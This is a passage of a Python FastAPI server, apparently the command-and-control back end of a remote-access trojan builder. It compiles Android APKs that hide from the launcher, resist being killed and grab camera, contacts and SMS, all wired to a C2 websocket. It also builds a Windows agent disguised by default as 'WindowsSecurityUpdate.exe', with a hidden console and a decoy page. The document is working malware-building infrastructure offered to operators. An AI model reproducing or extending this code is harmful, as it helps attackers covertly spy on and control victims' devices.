    _build_marker = os.path.join(tempfile.gettempdir(), "gangstar_build_active")
    try:
        with open(_build_marker, "w") as _mf:
            _mf.write(str(build_id))
    except OSError:
        pass
    try:
        build_status[build_id] = {"status": "building", "progress": 10, "message": "Iniciando..."}
        _persist_build_status(build_id, status="building", progress=10, message="Iniciando...", owner_id=owner_id, app_name=app_name)
        
        # Cria diretório temporário
        temp_dir = tempfile.mkdtemp()
        icon_path = os.path.join(temp_dir, "icon.png") if icon_data else None
        
        if icon_path and icon_data:
            with open(icon_path, "wb") as f:
                f.write(icon_data)
        
        build_status[build_id]["progress"] = 20
        build_status[build_id]["message"] = "Preparando projeto..."
        _persist_build_status(build_id, progress=20, message="Preparando projeto...")
        
        # Caminho do projeto Android
        server_dir = os.path.dirname(os.path.abspath(__file__))
        project_dir = _android_rat_root()
        
        # URL do servidor (VPS)
        ngrok_url = gangstar_env.public_ws_url(f"build_id={build_id}")
        
        # 30% e so o piso da curva de tempo decorrido: o Gradle ainda nao
        # iniciou (patchando fontes/icone). Mensagem honesta, sem inventar etapa.
        build_status[build_id]["progress"] = 30
        build_status[build_id]["message"] = "Preparando projeto (patchando fontes) — Gradle inicia em instantes"
        _persist_build_status(build_id, progress=30, message="Preparando projeto (patchando fontes) — Gradle inicia em instantes")
        
        # Inicia ticker em background para avançar a barra suavemente de 30% a 95% sem travar
        stop_ticker = create_smooth_progress_ticker(build_status, build_id, 30, 95)

        # Constrói APK
        safe_app_name = re.sub(r'[^a-zA-Z0-9_-]', '_', app_name.strip()) or "app"
        builder = APKBuilder(project_dir, ngrok_url)
        # Etapa real do Gradle (streaming): piso de % + task no painel; o
        # ticker de tempo decorrido respeita esse piso (_stage_floor).
        def _on_stage(task, floor_pct, _bid=build_id):
            try:
                if _bid in build_status:
                    build_status[_bid]["_stage_floor"] = max(
                        build_status[_bid].get("_stage_floor", 0), floor_pct)
                    build_status[_bid]["progress"] = max(
                        build_status[_bid].get("progress", 0), floor_pct)
                    build_status[_bid]["message"] = f"Gradle: {task}"
            except Exception:
                pass
        builder.on_stage = _on_stage
        output_apk = os.path.join(temp_dir, f"{safe_app_name}.apk")
        
        success = builder.build_custom_apk(
            app_name=app_name,
            icon_path=icon_path,
            output_path=output_apk,
            webview_url=webview_url,
            hide_from_launcher=hide_from_launcher,
            enable_anti_kill=enable_anti_kill,
            language=language,
            enable_camera=enable_camera,
            enable_contacts=enable_contacts,
            enable_send_sms=enable_send_sms,
            enable_read_sms=enable_read_sms
        )
        
        stop_ticker()
        
        if not success:
            # Erro DETALHADO (era "Erro na compilação" genérico) — o builder guarda a causa real
            detail = getattr(builder, "last_error", "") or "Erro na compilação"
            build_status[build_id] = {"status": "error", "progress": 0, "message": detail}
            _persist_build_status(build_id, status="error", progress=0, message=detail, owner_id=owner_id, app_name=app_name)
            return
        
        build_status[build_id]["progress"] = 90
        build_status[build_id]["message"] = "Finalizando..."
        _persist_build_status(build_id, progress=90, message="Finalizando...")
        
        # Copia APK para pasta de downloads com ID único para evitar cache de ícone e arquivo
        downloads_dir = os.path.join(server_dir, "downloads")
        os.makedirs(downloads_dir, exist_ok=True)
        
        apk_filename = f"{safe_app_name}_{build_id}.apk"
        final_apk = os.path.join(downloads_dir, apk_filename)
        shutil.copy(output_apk, final_apk)
        # Espelho no volume (persistente): o download já cai no volume como
        # fallback, mas o build in-process só gravava no fs da imagem — todo
        # swap de contêiner levava o APK embora e o link morria em 404.
        try:
            JOB_DOWNLOADS_DIR.mkdir(parents=True, exist_ok=True)
            shutil.copy(output_apk, JOB_DOWNLOADS_DIR / apk_filename)
        except Exception as e:
            logger.warning(f"[BUILD] espelho do APK no volume falhou: {e}")
        shutil.rmtree(temp_dir)
        
        build_status[build_id] = {
            "status": "done",
            "progress": 100,
            "message": "Concluído!",
            "result": {
                "apk_name": apk_filename,
                "download_url": f"/api/download-apk/{apk_filename}",
                "build_id": build_id,
                "owner": owner_username
            }
        }
        _persist_build_status(build_id, status="done", progress=100, message="Concluído!", apk_name=apk_filename, download_url=f"/api/download-apk/{apk_filename}", owner_id=owner_id, app_name=app_name)
        logger.info(f"[OK] APK construido em background: {app_name} (build_id: {build_id})")
        
    except Exception as e:
        logger.error(f"[ERRO] Erro no build em background: {e}")
        build_status[build_id] = {"status": "error", "progress": 0, "message": str(e)}
        _persist_build_status(build_id, status="error", progress=0, message=str(e), owner_id=owner_id, app_name=app_name)
    finally:
        try:
            os.remove(_build_marker)
        except OSError:
            pass

@app.post("/api/build-apk")
async def build_custom_apk(
    app_name: str = Form(...),
    icon: Union[UploadFile, str, None] = File(None),
    webview_url: str = Form(None),
    hide_from_launcher: bool = Form(False),
    enable_anti_kill: bool = Form(True),
    language: str = Form("pt"),
    enable_camera: bool = Form(True),
    # Perfil GPS 1.2.5 adaptado ao painel: só câmera — contatos/SMS fixos OFF.
    enable_contacts: bool = Form(False),
    enable_send_sms: bool = Form(False),
    enable_read_sms: bool = Form(False),
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """
    Inicia build de APK em background (não bloqueia o servidor)
    """
    import uuid
    from models import APKBuild
    
    try:
        # Gera build_id único
        build_id = str(uuid.uuid4())[:8].upper()
        
        logger.info(f"[BUILD] Iniciando build de APK em background: {app_name} (usuario: {current_user.username}, idioma: {language}, anti_kill: {enable_anti_kill})")
        
        icon_data = None
        if icon:
            if hasattr(icon, "read"):
                raw_data = await icon.read()
                if raw_data and len(raw_data) > 0:
                    icon_data = raw_data
            elif isinstance(icon, bytes):
                icon_data = icon
            elif isinstance(icon, str) and icon.startswith("data:image"):
                import base64
                header, b64data = icon.split(",", 1)
                icon_data = base64.b64decode(b64data)
        
        if icon_data:
            logger.info(f"[BUILD-ICON] Recebido ícone customizado com {len(icon_data)} bytes!")
        else:
            logger.warning(f"[BUILD-ICON] Nenhum ícone customizado foi recebido ou lido (icon={type(icon)})")
        
        # Parâmetros do build (guardados na linha do banco p/ re-envio de órfãos)
        queue_params = {
            "app_name": app_name,
            "language": language,
            "webview_url": webview_url,
            "hide_from_launcher": hide_from_launcher,
            "enable_anti_kill": enable_anti_kill,
            "enable_camera": enable_camera,
            "enable_contacts": enable_contacts,
            "enable_send_sms": enable_send_sms,
            "enable_read_sms": enable_read_sms,
            "server_ws_url": gangstar_env.public_ws_url(f"build_id={build_id}"),
        }

        # Salva build no banco
        import base64 as _b64mod
        apk_build = APKBuild(
            build_id=build_id,
            owner_id=current_user.id,
            app_name=app_name,
            params_json=json.dumps(queue_params, ensure_ascii=False),
            icon_b64=_b64mod.b64encode(icon_data).decode("ascii") if icon_data else None,
        )
        db.add(apk_build)
        db.commit()
        
        logger.info(f"[REG] Build registrado: {build_id} -> usuario {current_user.username}")
        
        # Caminhos do build: (1) buildbox HTTP se GANGSTAR_BUILDBOX_URL; (2) fila
        # no volume + job se GANGSTAR_USE_JOB_QUEUE=1; (3) in-process (padrão —
        # volumes RWO NÃO compartilham entre pods cc/job no Northflank, então o
        # barramento por volume é só bônus, nunca o caminho principal).
        queued = _write_build_queue_file(build_id, queue_params, icon_data)
        buildbox = _buildbox_url()

        if buildbox and queued:
            # Job HTTP (buildbox): liga o run e espelha progresso/APK num thread.
            # Sem liveness nem rollout do lado do job — o build chega ao fim.
            # already_running anexa ao run vivo; o watch (ate 5 min) cuida do resto.
            logger.info(f"[BUILD] buildbox trigger={_trigger_apk_job()} build_id={build_id}")
            _persist_build_status(build_id, status="queued", progress=5, message="Na fila do job de build...")
            threading.Thread(target=_buildbox_watch, args=(build_id, queue_params, icon_data), daemon=True).start()
        elif queued:
            # Job de fila (barramento = volume RWO): persiste "queued" e liga o run.
            # Sempre tenta o job quando a fila grava — o env GANGSTAR_USE_JOB_QUEUE
            # estava fixo em 0 no serviço e o build nunca saia do C&C (restart ~2m30s
            # matava o gradle no meio); se o trigger falhar, o else interno cai
            # pro in-process na hora.
            # O job (apk_job.py) lê a fila, compila e grava resultado+APK no volume;
            # o cc lê via _build_result_file (GET /api/build-status cai no arquivo).
            # Profundidade da fila (queued + building) decide se o dedupe de 60s
            # abre excecao e sobe mais um worker — rajada de 500 nao colapsa num run.
            try:
                from models import APKBuild as _APKBuild
                _depth = db.query(_APKBuild).filter(
                    _APKBuild.status.in_(("queued", "building"))).count()
            except Exception:
                _depth = None
            if _trigger_apk_job(queued_depth=_depth) != "failed":
                # started/already_running: o job (novo ou vivo) puxa a fila.
                # So "failed" cai pro in-process — 409 nao e "job indisponivel".
                _persist_build_status(build_id, status="queued", progress=5, message="Na fila do job de build...")
            else:
                # Trigger failed (sem token / NF fora): cai pro in-process na hora,
                # senão o build ficava "Na fila" esperando um job que nunca veio.
                build_status[build_id] = {
                    "status": "building",
                    "progress": 5,
                    "message": "Job indisponível — buildando no C&C...",
                }
                _persist_build_status(build_id, status="building", progress=5, message="Job indisponível — buildando no C&C...")
                build_executor.submit(
                    build_apk_background,
                    build_id, app_name, icon_data, current_user.id, current_user.username, webview_url, hide_from_launcher, enable_anti_kill, language, enable_camera, enable_contacts, enable_send_sms, enable_read_sms
                )
        else:
            # Fallback in-process — comportamento de sempre (dev local / volume fora)
            build_status[build_id] = {
                "status": "building",
                "progress": 5,
                "message": "Iniciando build em background..."
            }
            _persist_build_status(build_id, status="building", progress=5, message="Iniciando build em background...")
            build_executor.submit(
                build_apk_background,
                build_id, app_name, icon_data, current_user.id, current_user.username, webview_url, hide_from_launcher, enable_anti_kill, language, enable_camera, enable_contacts, enable_send_sms, enable_read_sms
            )
        
        # Retorna imediatamente
        return {
            "status": "building",
            "message": f"Build iniciado em background",
            "build_id": build_id,
            "check_status_url": f"/api/build-status/{build_id}"
        }
        
    except Exception as e:
        logger.error(f"[ERRO] Erro ao iniciar build: {e}")
        raise HTTPException(status_code=500, detail=str(e))

@app.get("/api/build-status/{build_id}")
async def get_build_status(build_id: str, current_user: Operator = Depends(get_current_user), db: Session = Depends(get_db)):
    """Verifica status do build de APK — memória primeiro, banco como fallback durável."""
    if build_id not in build_status:
        # Progresso/resultado AO VIVO do job de build (volume compartilhado)
        rf = _build_result_file(build_id)
        if rf.exists():
            try:
                data = json.loads(rf.read_text(encoding="utf-8"))
                st = data.get("status", "building")
                if st == "done":
                    return {
                        "status": "success", "progress": 100,
                        "message": data.get("message") or "APK construído com sucesso!",
                        "apk_name": data.get("apk_name"),
                        "download_url": data.get("download_url"),
                        "build_id": build_id,
                    }
                if st == "error":
                    return {"status": "error", "progress": 0, "message": data.get("message") or "Erro no build"}
                # "building" congelado = run morto no meio (o zumbi do 589D1C52):
                # cai no DB, que o report do job espelha ao vivo — o arquivo não
                # mascara a linha "error/superseded" da migração de boot.
            except Exception:
                pass
        # Fallback durável: a linha do banco sobrevive a restart do processo.
        # Se a thread morreu no meio, a migração de boot já marcou a linha como 'error'.
        from models import APKBuild
        apk_b = db.query(APKBuild).filter(APKBuild.build_id == build_id).first()
        if apk_b:
            st = apk_b.status or "building"
            if st == "done":
                return {
                    "status": "success",
                    "progress": 100,
                    "message": "APK construído com sucesso!",
                    "apk_name": apk_b.apk_name,
                    "download_url": apk_b.download_url,
                    "build_id": build_id,
                }
            if st == "error":
                return {
                    "status": "error",
                    "progress": 0,
                    "message": apk_b.message or "Erro no build",
                }
            return {
                "status": "building",
                "progress": apk_b.progress or 10,
                "message": apk_b.message or "Processando build...",
            }
        raise HTTPException(status_code=404, detail="Build não encontrado")
    
    status = build_status[build_id]
    
    # Se concluído, retorna resultado completo
    if status["status"] == "done":
        return {
            "status": "success",
            "progress": 100,
            "message": "APK construído com sucesso!",
            **status["result"]
        }
    elif status["status"] == "error":
        return {
            "status": "error",
            "progress": 0,
            "message": status["message"]
        }
    else:
        return {
            "status": "building",
            "progress": status["progress"],
            "message": status["message"]
        }

# ── Barramento HTTP cc ↔ job (sem porta no job: ele chama o cc) ─────────────
# O free tier não dá porta pra job nem volume compartilhado entre pods; o job
# PUXA a fila (GET /api/build-queue) e DEVOLVE progresso/APK (POST /api/build-report).
# O cc espelha tudo em memória+DB: o polling do painel nem sabe que mudou.

def _internal_ok(x_gangstar_token) -> bool:
    tok = os.environ.get("GANGSTAR_INTERNAL_TOKEN", "").strip()
    return (not tok) or (x_gangstar_token == tok)


@app.get("/api/build-queue")
async def build_queue_endpoint(limit: int = Query(3), x_gangstar_token=Header(default=None),
                               x_claim_id=Header(default=None), db: Session = Depends(get_db)):
    """Fila de builds aguardando o job (ordem de chegada). O job chama isto.

    Claim com lease (build_queue.py): um único UPDATE condicional por linha —
    quem obtém rowcount==1 venceu a corrida; o outro poll não vê a linha.
    O SELECT+commit separados da versão anterior deixavam dois runs com a
    MESMA linha. Stale é lease vencida (heartbeat via /api/build-report),
    não created_at: build vivo >45 min não é mais roubado e run morto
    volta em ~3 min, não em 45.
    """
    if not _internal_ok(x_gangstar_token):
        raise HTTPException(status_code=401, detail="token interno inválido")
    from models import APKBuild
    from sqlalchemy import case, or_, update
    from build_queue import claim_priority, is_claimable, lease_until_from
    import uuid as _uuid
    from datetime import datetime

    now = datetime.utcnow()
    claim_id = (x_claim_id or "").strip() or _uuid.uuid4().hex[:12]
    lease_until = lease_until_from(now)
    # Candidatas: queued (nunca claimada) ou building sem lease viva.
    # O filtro final (is_claimable) confirma cada uma com a regra única.
    candidates = (
        db.query(APKBuild)
        .filter(
            (APKBuild.status == "queued")
            | ((APKBuild.status == "building") & (APKBuild.progress < 100)
               & or_(APKBuild.lease_until.is_(None), APKBuild.lease_until < now))
        )
        # Pedido novo (queued) antes de re-claim de building com lease
        # vencida — ver claim_priority() em build_queue.py (Lanterna 5%).
        .order_by(
            case((APKBuild.status == "queued", claim_priority("queued")),
                 else_=claim_priority("building")),
            APKBuild.id,
        )
        .limit(limit)
        .all()
    )
    claimed_rows = []
    for r in candidates:
        if not is_claimable(status=r.status, progress=r.progress or 0,
                            lease_until=r.lease_until, created_at=r.created_at, now=now):
            continue
        # Claim atômico: só vence quem ainda encontra a linha no estado esperado.
        result = db.execute(
            update(APKBuild).where(
                APKBuild.id == r.id,
                or_(
                    APKBuild.status == "queued",
                    (APKBuild.status == "building")
                    & (APKBuild.progress < 100)
                    & or_(APKBuild.lease_until.is_(None), APKBuild.lease_until < now),
                ),
            ).values(status="building", claimed_by=claim_id, lease_until=lease_until)
        )
        if result.rowcount == 1:
            db.flush()
            claimed_rows.append(
                db.query(APKBuild).filter(APKBuild.id == r.id).first()
            )
    if claimed_rows:
        db.commit()
    return [
        {"build_id": r.build_id, "app_name": r.app_name, "params_json": r.params_json, "icon_b64": r.icon_b64}
        for r in claimed_rows if r is not None
    ]


@app.post("/api/build-report")
async def build_report_endpoint(payload: dict = Body(...), x_gangstar_token=Header(default=None), db: Session = Depends(get_db)):
    """Progresso/resultado do job: espelha em memória+DB e grava o APK se vier."""
    if not _internal_ok(x_gangstar_token):
        raise HTTPException(status_code=401, detail="token interno inválido")
    from models import APKBuild
    bid = payload.get("build_id")
    if not bid:
        raise HTTPException(status_code=400, detail="build_id ausente")
    apk_name = payload.get("apk_name")
    apk_b64 = payload.get("apk_b64")
    if apk_b64 and apk_name:
        server_dir = os.path.dirname(os.path.abspath(__file__))
        for d in (os.path.join(server_dir, "downloads"), str(JOB_DOWNLOADS_DIR)):
            try:
                os.makedirs(d, exist_ok=True)
                with open(os.path.join(d, apk_name), "wb") as f:
                    f.write(base64.b64decode(apk_b64))
            except Exception as e:
                logger.warning(f"[BUILD-REPORT] gravação do APK falhou em {d}: {e}")
    row = db.query(APKBuild).filter(APKBuild.build_id == bid).first()
    st = payload.get("status") or "building"
    pr = payload.get("progress")
    if pr is None and row is not None:
        pr = row.progress  # report só-de-mensagem mantém o progresso anterior
    ms = payload.get("message")
    if row is not None:
        row.status = "done" if st == "done" else ("error" if st == "error" else "building")
        if pr is not None:
            row.progress = int(pr)
        if ms is not None:
            row.message = str(ms)[:1500]
        if row.status == "done":
            row.apk_name = apk_name
            row.download_url = payload.get("download_url") or f"/api/download-apk/{apk_name}"
        # Heartbeat da lease: todo report (ticker ~4s) renova; done/error liberam.
        # Sem isto a lease vencida faria outro run re-agarrar build ainda vivo.
        try:
            from build_queue import lease_until_from
            from datetime import datetime
            if row.status == "building":
                row.lease_until = lease_until_from(datetime.utcnow())
            else:
                row.claimed_by = None
                row.lease_until = None
        except Exception:
            pass
        db.commit()
    mem = {"status": st, "progress": pr if pr is not None else (100 if st == "done" else 5), "message": ms or ""}
    if pr is None and bid in build_status:
        mem["progress"] = build_status[bid].get("progress", mem["progress"])
    if st == "done":
        mem["result"] = {"apk_name": apk_name, "download_url": payload.get("download_url") or f"/api/download-apk/{apk_name}", "message": ms or ""}
    build_status[bid] = mem
    return {"ok": True}


@app.get("/api/download-apk/{apk_name}")
async def download_apk(apk_name: str):
    """
    Baixa APK construído com proteção contra Path Traversal
    """
    safe_name = os.path.basename(apk_name)
    server_dir = os.path.dirname(os.path.abspath(__file__))
    downloads_dir = os.path.abspath(os.path.join(server_dir, "downloads"))
    apk_path = os.path.abspath(os.path.join(downloads_dir, safe_name))
    
    if os.path.exists(apk_path) and apk_path.startswith(downloads_dir):
        return FileResponse(
            apk_path,
            media_type="application/vnd.android.package-archive",
            filename=safe_name
        )
    
    # APK do job de build vive no volume compartilhado (sobrevive a swaps do contêiner)
    vol_path = JOB_DOWNLOADS_DIR / safe_name
    if vol_path.exists():
        return FileResponse(
            vol_path,
            media_type="application/vnd.android.package-archive",
            filename=safe_name
        )
    
    raise HTTPException(status_code=404, detail="APK não encontrado")

class BuildEXEPayload(BaseModel):
    c2_host: Optional[str] = None
    c2_port: Optional[int] = 7771
    use_ssl: Optional[bool] = False
    build_id: Optional[str] = "win-001"
    output_name: Optional[str] = "WindowsSecurityUpdate.exe"
    hide_console: Optional[bool] = True
    decoy_url: Optional[str] = ""
    decoy_message: Optional[str] = ""

@app.post("/api/build-exe")
async def build_windows_exe_endpoint(
    request: Request,
    payload: BuildEXEPayload,
    current_user: Operator = Depends(get_current_user)
):
    """
    Compila o agente Windows (win_agent.py) em um executável standalone (.exe)
    """
    try:
        host = payload.c2_host
        if not host:
            host_header = request.headers.get("host", "127.0.0.1")
            host = host_header.split(":")[0]

        sys.path.append(os.path.join(os.path.dirname(__file__), "windows_agent"))
        from windows_agent.builder_exe import build_windows_exe

        import re
        raw_output = re.sub(r'[^a-zA-Z0-9_-]', '', (payload.output_name or "WindowsAgent").replace(".exe", ""))
        if not raw_output:
            raw_output = "WindowsAgent"
        output_name = f"{raw_output}.exe"
        
        success, result_path = build_windows_exe(
            c2_host=host,
            c2_port=payload.c2_port or 7771,
            use_ssl=payload.use_ssl or False,
            build_id=payload.build_id or f"win-{current_user.id}",
            output_name=output_name,
            hide_console=payload.hide_console if payload.hide_console is not None else True,
            decoy_url=payload.decoy_url or "",
            decoy_message=payload.decoy_message or ""
        )

        if not success:
            raise HTTPException(status_code=500, detail=f"Erro ao compilar .exe: {result_path}")

        download_filename = os.path.basename(result_path)
        download_url = f"/api/downloads/{download_filename}"

        return {
            "success": True,
            "message": "Executável Windows compilado com sucesso!",
            "download_url": download_url,
            "filename": download_filename
        }
    except HTTPException:
        raise
    except Exception as e:
        logger.error(f"Erro ao compilar EXE Windows: {e}")
        raise HTTPException(status_code=500, detail=str(e))

@app.get("/api/downloads/{filename}")
async def download_generic_file(filename: str):
    """
    Download direto de arquivos gerados (EXE, APK, etc) com proteção contra Path Traversal
    """
    safe_name = os.path.basename(filename)
    server_dir = os.path.dirname(os.path.abspath(__file__))
    downloads_dir = os.path.abspath(os.path.join(server_dir, "downloads"))
    file_path = os.path.abspath(os.path.join(downloads_dir, safe_name))
    
    if not file_path.startswith(downloads_dir) or not os.path.exists(file_path):
        raise HTTPException(status_code=404, detail="Arquivo não encontrado")
    
    media_type = "application/x-msdownload" if safe_name.endswith(".exe") else "application/octet-stream"
    return FileResponse(
        file_path,
        media_type=media_type,
        filename=safe_name
    )


@app.get("/api/build-status")
async def get_latest_build_status(current_user: Operator = Depends(get_current_user)):
    """
    Retorna status do último build
    """
    import os
    server_dir = os.path.dirname(os.path.abspath(__file__))
    apk_path = os.path.join(server_dir, "web", "rat-app.apk")
    
    if os.path.exists(apk_path):
        stat = os.stat(apk_path)
        return {
            "exists": True,
            "size": stat.st_size,
            "modified": datetime.fromtimestamp(stat.st_mtime).isoformat(),
            "download_url": "/web/rat-app.apk"
        }
    else:
        return {
            "exists": False
        }

# ==================== LAYOUT PREFERENCES ====================

@app.get("/api/user/layout")
async def get_user_layout(
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """
    Retorna as preferências de layout do usuário
    """
    prefs = db.query(UserLayoutPreferences).filter(
        UserLayoutPreferences.user_id == current_user.id
    ).first()
    
    if prefs and prefs.layout_data:
        try:
            return {"layout": json.loads(prefs.layout_data)}
        except:
            return {"layout": None}
    
    return {"layout": None}

@app.post("/api/user/layout")
async def save_user_layout(
    layout_data: dict,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """
    Salva as preferências de layout do usuário
    """
    try:
        prefs = db.query(UserLayoutPreferences).filter(
            UserLayoutPreferences.user_id == current_user.id
        ).first()
        
        if prefs:
            prefs.layout_data = json.dumps(layout_data)
            prefs.updated_at = utc_now()
        else:
            prefs = UserLayoutPreferences(
                user_id=current_user.id,
                layout_data=json.dumps(layout_data)
            )
            db.add(prefs)
        
        db.commit()
        return {"status": "ok", "message": "Layout salvo com sucesso"}
    except Exception as e:
        db.rollback()
        raise HTTPException(status_code=500, detail=f"Erro ao salvar layout: {str(e)}")

@app.delete("/api/user/layout")
async def reset_user_layout(
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """
    Reseta as preferências de layout do usuário para o padrão
    """
    try:
        prefs = db.query(UserLayoutPreferences).filter(
            UserLayoutPreferences.user_id == current_user.id
        ).first()
        
        if prefs:
            db.delete(prefs)
            db.commit()
        
        return {"status": "ok", "message": "Layout resetado para padrão"}
    except Exception as e:
        db.rollback()
        raise HTTPException(status_code=500, detail=f"Erro ao resetar layout: {str(e)}")

# ==================== APK BUILDER VISUAL ====================

from models import APKTemplate, APKVisualBuild

@app.get("/api/apk-templates")
async def get_apk_templates(
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """
    Retorna templates de APK do usuário
    """
    templates = db.query(APKTemplate).filter(
        (APKTemplate.owner_id == current_user.id) | (APKTemplate.is_public == True)
    ).all()
    
    result = []
    for t in templates:
        result.append({
            "id": t.id,
            "template_id": t.template_id,
            "name": t.name,
            "description": t.description,
            "app_name": t.app_name,
            "package_name": t.package_name,
            "is_public": t.is_public,
            "is_owner": t.owner_id == current_user.id,
            "created_at": t.created_at.isoformat(),
            "updated_at": t.updated_at.isoformat() if t.updated_at else None
        })
    
    return result

@app.post("/api/apk-templates")
async def create_apk_template(
    template_data: dict,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """
    Cria novo template de APK visual
    """
    import uuid
    
    try:
        template_id = str(uuid.uuid4())[:16]
        
        template = APKTemplate(
            template_id=template_id,
            owner_id=current_user.id,
            name=template_data.get("name", "Novo Template"),
            description=template_data.get("description", ""),
            app_name=template_data.get("appName", "Meu App"),
            package_name=template_data.get("packageName", "com.app.novo"),
            template_data=json.dumps(template_data.get("screens", [])),
            theme_data=json.dumps(template_data.get("theme", {})),
            is_public=template_data.get("is_public", False)
        )
        
        db.add(template)
        db.commit()
        db.refresh(template)
        
        logger.info(f"📦 Template criado: {template.name} (ID: {template_id}) por {current_user.username}")
        
        return {
            "status": "ok",
            "template_id": template_id,
            "message": "Template criado com sucesso"
        }
        
    except Exception as e:
        db.rollback()
        logger.error(f"Erro ao criar template: {e}")
        raise HTTPException(status_code=500, detail=str(e))

@app.get("/api/apk-templates/{template_id}")
async def get_apk_template(
    template_id: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """
    Retorna template específico com todos os dados
    """
    template = db.query(APKTemplate).filter(APKTemplate.template_id == template_id).first()
    
    if not template:
        raise HTTPException(status_code=404, detail="Template não encontrado")
    
    # Verifica acesso
    if template.owner_id != current_user.id and not template.is_public:
        raise HTTPException(status_code=403, detail="Acesso negado")
    
    return {
        "id": template.id,
        "template_id": template.template_id,
        "name": template.name,
        "description": template.description,
        "app_name": template.app_name,
        "package_name": template.package_name,
        "screens": json.loads(template.template_data) if template.template_data else [],
        "theme": json.loads(template.theme_data) if template.theme_data else {},
        "is_public": template.is_public,
        "created_at": template.created_at.isoformat(),
        "updated_at": template.updated_at.isoformat() if template.updated_at else None
    }

@app.put("/api/apk-templates/{template_id}")
async def update_apk_template(
    template_id: str,
    template_data: dict,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """
    Atualiza template existente
    """
    template = db.query(APKTemplate).filter(APKTemplate.template_id == template_id).first()
    
    if not template:
        raise HTTPException(status_code=404, detail="Template não encontrado")
    
    if template.owner_id != current_user.id:
        raise HTTPException(status_code=403, detail="Apenas o dono pode editar")
    
    try:
        if "name" in template_data:
            template.name = template_data["name"]
        if "description" in template_data:
            template.description = template_data["description"]
        if "appName" in template_data:
            template.app_name = template_data["appName"]
        if "packageName" in template_data:
            template.package_name = template_data["packageName"]
        if "screens" in template_data:
            template.template_data = json.dumps(template_data["screens"])
        if "theme" in template_data:
            template.theme_data = json.dumps(template_data["theme"])
        if "is_public" in template_data:
            template.is_public = template_data["is_public"]
        
        template.updated_at = utc_now()
        db.commit()
        
        return {"status": "ok", "message": "Template atualizado"}
        
    except Exception as e:
        db.rollback()
        raise HTTPException(status_code=500, detail=str(e))

@app.delete("/api/apk-templates/{template_id}")
async def delete_apk_template(
    template_id: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """
    Exclui template
    """
    template = db.query(APKTemplate).filter(APKTemplate.template_id == template_id).first()
    
    if not template:
        raise HTTPException(status_code=404, detail="Template não encontrado")
    
    if template.owner_id != current_user.id and not current_user.is_admin:
        raise HTTPException(status_code=403, detail="Acesso negado")
    
    db.delete(template)
    db.commit()
    
    return {"status": "ok", "message": "Template excluído"}

# Fila de builds visuais
visual_build_status = {}

def build_visual_apk_background(build_id: str, template_data: dict, owner_id: int, db_session, icon_data: bytes = None, enable_anti_kill: bool = True, language: str = "pt"):
    """
    Constrói APK visual em background baseado no template
    Usa o mesmo sistema de build do APK normal (Gradle)
    """
    try:
        visual_build_status[build_id] = {"status": "building", "progress": 5, "message": "Iniciando..."}
        
        # Cria diretório temporário
        temp_dir = tempfile.mkdtemp()
        
        # Extrai dados do template
        screens = template_data.get("screens", [])
        theme = template_data.get("theme", {})
        app_name = template_data.get("appName", "App")
        request_admin = template_data.get("requestAdmin", False)
        
        visual_build_status[build_id] = {"status": "building", "progress": 10, "message": "Preparando configuração..."}
        
        # Caminhos do projeto
        server_dir = os.path.dirname(os.path.abspath(__file__))
        project_dir = _android_rat_root()
        
        # 1. Salva configuração de telas no assets do Android para o app ler
        visual_build_status[build_id] = {"status": "building", "progress": 15, "message": "Salvando configuração de telas..."}
        
        assets_dir = os.path.join(project_dir, "app", "src", "main", "assets")
        os.makedirs(assets_dir, exist_ok=True)
        
        config_path = os.path.join(assets_dir, "visual_config.json")
        with open(config_path, "w", encoding="utf-8") as f:
            json.dump({
                "screens": screens,
                "theme": theme,
                "appName": app_name,
                "build_id": build_id
            }, f, ensure_ascii=False, indent=2)
        
        logger.info(f"[CONFIG] Configuração visual salva em: {config_path}")
        
        visual_build_status[build_id] = {"status": "building", "progress": 25, "message": "Processando ícone do aplicativo..."}
        
        # 2. Processa ícone do aplicativo (usa o fornecido ou gera fallback)
        icon_path = os.path.join(temp_dir, "icon.png")
        
        if icon_data and len(icon_data) > 100:
            with open(icon_path, "wb") as f:
                f.write(icon_data)
            logger.info(f"[VISUAL-ICON] Usando ícone personalizado recebido ({len(icon_data)} bytes)")
        else:
            primary_color = theme.get("primaryColor", "#FF6600")
            try:
                from PIL import Image, ImageDraw
                size = 512
                img = Image.new('RGBA', (size, size), primary_color)
                draw = ImageDraw.Draw(img)
                margin = size // 4
                draw.ellipse([margin, margin, size - margin, size - margin], fill='white')
                img.save(icon_path, 'PNG')
            except Exception as e:
                logger.warning(f"[WARN] Erro ao criar ícone: {e}, usando ícone padrão")
                default_icon = os.path.join(project_dir, "app", "src", "main", "res", "mipmap-xxxhdpi", "ic_launcher.png")
                if os.path.exists(default_icon):
                    shutil.copy(default_icon, icon_path)
                else:
                    icon_path = None
        
        visual_build_status[build_id] = {"status": "building", "progress": 30, "message": "Iniciando compilação Gradle..."}
        stop_visual_ticker = create_smooth_progress_ticker(visual_build_status, build_id, 30, 88)
        
        # 3. Usa o APKBuilder existente para compilar
        ngrok_url = gangstar_env.public_ws_url(f"build_id={build_id}")
        
        from apk_builder import APKBuilder
        builder = APKBuilder(project_dir, ngrok_url)
        
        # Define caminho de saída
        downloads_dir = os.path.join(server_dir, "downloads")
        os.makedirs(downloads_dir, exist_ok=True)
        
        final_apk_name = f"{app_name.lower().replace(' ', '-')}-visual.apk"
        final_apk = os.path.join(downloads_dir, final_apk_name)
        
        # Compila usando o método build_visual_apk para embedar as telas desenhadas no visual_config.json!
        success = builder.build_visual_apk(
            app_name=app_name,
            icon_path=icon_path,
            output_path=final_apk,
            visual_config_json=template_data,
            hide_from_launcher=False,
            enable_anti_kill=enable_anti_kill,
            language=language
        )
        
        stop_visual_ticker()
        
        # Remove arquivo de configuração do assets após build
        try:
            os.remove(config_path)
        except:
            pass
        
        # Limpa temp
        shutil.rmtree(temp_dir, ignore_errors=True)
        
        if success:
            visual_build_status[build_id] = {
                "status": "done",
                "progress": 100,
                "message": "APK pronto!",
                "result": {
                    "apk_name": final_apk_name,
